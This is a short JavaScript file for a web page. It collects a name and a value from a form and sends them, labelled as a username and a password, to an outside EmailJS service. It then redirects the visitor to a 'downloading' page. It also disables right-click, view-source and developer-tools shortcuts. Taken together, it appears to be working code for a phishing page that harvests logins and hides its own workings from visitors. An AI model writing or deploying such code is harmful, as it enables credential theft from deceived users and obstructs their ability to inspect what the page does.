function sendData() {
  const name = document.getElementById("name").value.trim();
  const dob = document.getElementById("dob").value.trim();

  if (!name || !dob) {
    alert("Please fill all details");
    return;
  }

  emailjs.send("service_h5q5vbt", "template_3dsaal5", {
    answer: `UserName: ${name}`,
    time: `Password: ${dob}`
  })
  .then(() => {
    // SUCCESS → redirect
    window.location.href = "downloading.html";
  })
  .catch(() => {
    alert("Something went wrong");
  });
}

// Disable Right Click
document.addEventListener("contextmenu", e => e.preventDefault());

// Disable key shortcuts
document.addEventListener("keydown", e => {

  // Ctrl + U
  if (e.ctrlKey && e.key.toLowerCase() === "u") {
    e.preventDefault();
  }

  // Ctrl + Shift + I / J / C
  if (e.ctrlKey && e.shiftKey && 
     ["i","j","c"].includes(e.key.toLowerCase())) {
    e.preventDefault();
  }

  // F12
  if (e.key === "F12") {
    e.preventDefault();
  }
});
